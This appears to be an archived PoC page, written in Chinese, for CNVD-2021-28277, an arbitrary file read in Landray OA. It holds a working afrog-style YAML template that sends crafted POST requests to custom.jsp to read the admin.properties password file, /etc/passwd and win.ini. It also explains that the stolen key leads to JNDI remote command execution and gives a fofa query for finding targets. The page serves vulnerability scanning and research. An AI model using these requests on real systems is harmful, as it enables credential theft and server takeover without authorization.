---
title: 'CNVD-2021-28277: Landray OA Custom JSP file rread'
cve: ''
severity: 高危
type: ''
vendor: 蓝凌
product: Landray OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-28277.yaml
biupoc_url: https://poc.biu.life/ti/Zxp7LuiRQ1ZTPveVKHbVO7UpkNtAwDlQjQ8ow4pluyeBynkANwMPCyGv_vMTAPhxFaK1BorSX_ZPBXd8FwmVTgnuUgwqjFQREQ
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-28277
- https://github.com/Henry4E36/Landray-read
- https://www.cnblogs.com/pandana/p/14779233.html
- https://github.com/yggcwhat/CNVD-2021-28277
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-28277.yaml
- https://www.hackjie.com/docs/3288.html
- https://zhuanlan.zhihu.com/p/637421624
- https://github.com/projectdiscovery/nuclei-templates/issues/7993
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://blog.csdn.net/qq_33608000/article/details/136564066
---

# CNVD-2021-28277: Landray OA Custom JSP file rread

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Zxp7LuiRQ1ZTPveVKHbVO7UpkNtAwDlQjQ8ow4pluyeBynkANwMPCyGv_vMTAPhxFaK1BorSX_ZPBXd8FwmVTgnuUgwqjFQREQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Landray OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

深圳市蓝凌软件股份有限公司数字OA(EKP)存在任意文件读取漏洞。攻击者可利用漏洞获取敏感信息，读取配置文件得到密钥后访问 admin.do 即可利用 JNDI远程命令执行获取权限fofa: app="Landray-OA系统"

## PoC

```yaml
id: CNVD-2021-28277

info:
  name: Landray OA Custom JSP file rread
  author: B1anda0
  severity: critical
  verified: true
  description: |
    深圳市蓝凌软件股份有限公司数字OA(EKP)存在任意文件读取漏洞。攻击者可利用漏洞获取敏感信息，读取配置文件得到密钥后访问 admin.do 即可利用 JNDI远程命令执行获取权限
    fofa: app="Landray-OA系统"
  reference:
    - https://mp.weixin.qq.com/s/TkUZXKgfEOVqoHKBr3kNdw
  tags: landray,lfi,cnvd,cnvd2021
  created: 2023/06/16

rules:
  r0:
    request:
      method: POST
      path: /sys/ui/extend/varkind/custom.jsp
      body: var={"body":{"file":"/WEB-INF/KmssConfig/admin.properties"}}
    expression: response.status == 200 && response.body.bcontains(b'password') && response.body.bcontains(b'kmss.properties.encrypt.enabled')
  linux0:
    request:
      method: POST
      path: /sys/ui/extend/varkind/custom.jsp
      body: var={"body":{"file":"file:///etc/passwd"}}
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  windows0:
    request:
      method: POST
      path: /sys/ui/extend/varkind/custom.jsp
      body: var={"body":{"file":"file:///c://windows/win.ini"}}
    expression: response.status == 200 && response.body.bcontains(b"bit app support") && response.body.bcontains(b"fonts") && response.body.bcontains(b"extensions")
expression: r0() || windows0() || linux0()
```

独立文件：[`pocs/2025/2025_cnvd-2021-28277-landray-oa-custom-jsp-file-rread.yaml`](../../pocs/2025/2025_cnvd-2021-28277-landray-oa-custom-jsp-file-rread.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-28277.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-28277
- https://github.com/Henry4E36/Landray-read
- https://www.cnblogs.com/pandana/p/14779233.html
- https://github.com/yggcwhat/CNVD-2021-28277
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-28277.yaml
- https://www.hackjie.com/docs/3288.html
- https://zhuanlan.zhihu.com/p/637421624
- https://github.com/projectdiscovery/nuclei-templates/issues/7993
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://blog.csdn.net/qq_33608000/article/details/136564066
